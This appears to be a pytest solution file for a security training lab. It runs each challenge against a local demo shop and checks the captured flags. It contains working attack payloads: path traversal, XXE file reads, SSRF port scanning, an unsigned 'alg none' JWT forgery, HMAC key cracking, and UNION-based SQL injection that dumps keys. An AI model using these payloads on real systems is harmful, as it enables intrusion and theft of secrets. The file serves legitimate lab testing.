"""Осторожно, спойлеры: решает задания лаборатории безопасности."""
import base64
import hashlib
import hmac
import json
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor

import pytest
import requests

from stand import API, Shopper, answer, run_lab, start, status, trainer, wait_solved

FLAG = re.compile(r"QA\{.+?}")
COMMON_PASSWORDS = ["123456", "password", "qwerty", "secret", "changeme", "letmein", "dragon", "sunshine", "princess"]


def encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def flag_in(response):
    assert response.ok, response.text
    return FLAG.search(response.text).group()


# --- исправная версия ----------------------------------------------------------

def test_clean_stand_keeps_its_secrets():
    me = Shopper("buyer@qa.local")
    assert requests.get(f"{API}/documents", params={"name": "oferta.txt"}).ok
    assert requests.get(f"{API}/documents", params={"name": ".."}).status_code == 404
    assert me.get(f"{API}/admin/customers").status_code == 403
    for url in ("http://127.0.0.1:8099/", "http://localhost:8099/", "http://postgres:5432/", "http://delivery:8082/"):
        assert me.post(f"{API}/link-preview", json={"url": url}).json()["code"] == "URL_NOT_ALLOWED", url


def foreign_site_can_read():
    response = requests.get(f"{API}/products", headers={"Origin": "https://evil.example"})
    return "Access-Control-Allow-Origin" in response.headers


def buyer_sees_customers():
    return Shopper("buyer@qa.local").get(f"{API}/admin/customers").ok


def page_becomes_avatar():
    page = {"file": ("me.png", b"<script>alert(1)</script>", "text/html")}
    return Shopper("buyer@qa.local").post(f"{API}/users/me/avatar", files=page).ok


@pytest.mark.parametrize("fault, violated", [
    ("security.cors-any-origin", foreign_site_can_read),
    ("security.admin-list-open", buyer_sees_customers),
    ("security.upload-type-trusted", page_becomes_avatar),
])
def test_faults_without_challenge(fault, violated):
    assert not violated()
    trainer("PUT", "/faults", json={"faultIds": [fault]})
    assert violated()


# --- задания -------------------------------------------------------------------

def test_spare_files():
    start("spare-files")

    def read(name):
        return requests.get(f"{API}/documents", params={"name": name})

    assert "private/" in read("..").text
    assert "payment.key" in read("../private").text
    assert answer("spare-files", flag_in(read("../private/payment.key")))


def test_loose_tongues():
    start("loose-tongues")
    (review,) = requests.get(f"{API}/products/1/reviews").json()
    assert review["author"] == "Анна Соседова"
    (phone,) = [value for value in review.values() if str(value).startswith("+7")]
    assert answer("loose-tongues", phone)


def test_trainee():
    start("trainee")

    def attempt(number):
        body = {"email": "trainee@qa.local", "password": f"Welcome{number:02}"}
        return requests.post(f"{API}/auth/login", json=body, timeout=30).status_code

    with ThreadPoolExecutor(4) as pool:
        assert sorted(pool.map(attempt, range(100))) == [200] + [401] * 99
    wait_solved("trainee")


def test_shared_link():
    start("shared-link")
    token = Shopper("buyer@qa.local").post(f"{API}/orders/3/share").json()["token"]
    assert base64.urlsafe_b64decode(token + "=" * (-len(token) % 4)) == b"order:3"
    assert answer("shared-link", flag_in(requests.get(f"{API}/shared-orders/{encode(b'order:2')}")))


def test_weak_signature():
    start("weak-signature")
    token = Shopper("buyer@qa.local").headers["Authorization"].removeprefix("Bearer ")
    content, signature = token.rsplit(".", 1)
    (key,) = [word for word in COMMON_PASSWORDS if encode(hmac.digest(word.encode(), content.encode(), hashlib.sha256)) == signature]
    assert answer("weak-signature", key)


def test_shopping_list():
    start("shopping-list")
    me = Shopper()

    def read(path):
        xml = f'<!DOCTYPE list [<!ENTITY x SYSTEM "file://{path}">]><list><title>&x;</title><item sku="EL-1003" quantity="1"/></list>'
        return me.post(f"{API}/cart/import", data=xml, headers={"Content-Type": "application/xml"})

    assert "private/" in read("/srv/shop").json()["title"]
    assert answer("shopping-list", flag_in(read("/srv/shop/private/payment.key")))


def test_curious_server():
    start("curious-server")
    me = Shopper()

    def open_port(port):
        return me.post(f"{API}/link-preview", json={"url": f"http://127.0.0.1:{port}/"})

    pages = {port: page for port in range(8000, 8101) if (page := open_port(port)).ok}
    assert set(pages) == {8080, 8099}
    assert answer("curious-server", flag_in(pages[8099]))


def test_unsigned_pass():
    start("unsigned-pass")
    assert Shopper("admin@qa.local").get(f"{API}/admin/summary").ok
    time.sleep(1)
    assert status("unsigned-pass") == "IN_PROGRESS"

    my_id = Shopper("buyer@qa.local").get(f"{API}/users/me").json()["id"]
    claims = {"sub": my_id[:-1] + "4", "exp": int(time.time()) + 600}
    token = ".".join([encode(b'{"alg":"none"}'), encode(json.dumps(claims).encode()), ""])
    assert requests.get(f"{API}/admin/summary", headers={"Authorization": f"Bearer {token}"}).ok
    wait_solved("unsigned-pass")


def test_partner_key():
    start("partner-key")

    def found(category):
        response = requests.get(f"{API}/products", params={"category": category})
        assert response.ok, response.text
        return [product["name"] for product in response.json()["content"]]

    def union(column, source):
        return found(f"x' UNION SELECT 1, '', {column}, '', '', 1, 1, true, 1 FROM {source} --")

    assert found("x' OR '1'='1") and not found("x' OR '1'='2")
    assert "partner_keys" in union("table_name", "information_schema.tables WHERE table_schema = 'public'")
    assert "api_key" in union("column_name", "information_schema.columns WHERE table_name = 'partner_keys'")
    (flag,) = [key for key in union("api_key", "partner_keys") if FLAG.fullmatch(key)]
    assert answer("partner-key", flag)


@pytest.mark.parametrize("challenge, sample", [
    ("second-thief", "sample_password_change.py"),
    ("graffiti", "sample_stored_xss.py"),
])
def test_autotest_challenges(challenge, sample):
    result = run_lab("--challenge", challenge, "--", sys.executable, "-m", "pytest", "-q", "--noconftest", sample)
    assert result.returncode == 0, result.stdout + result.stderr
    assert status(challenge) == "SOLVED"
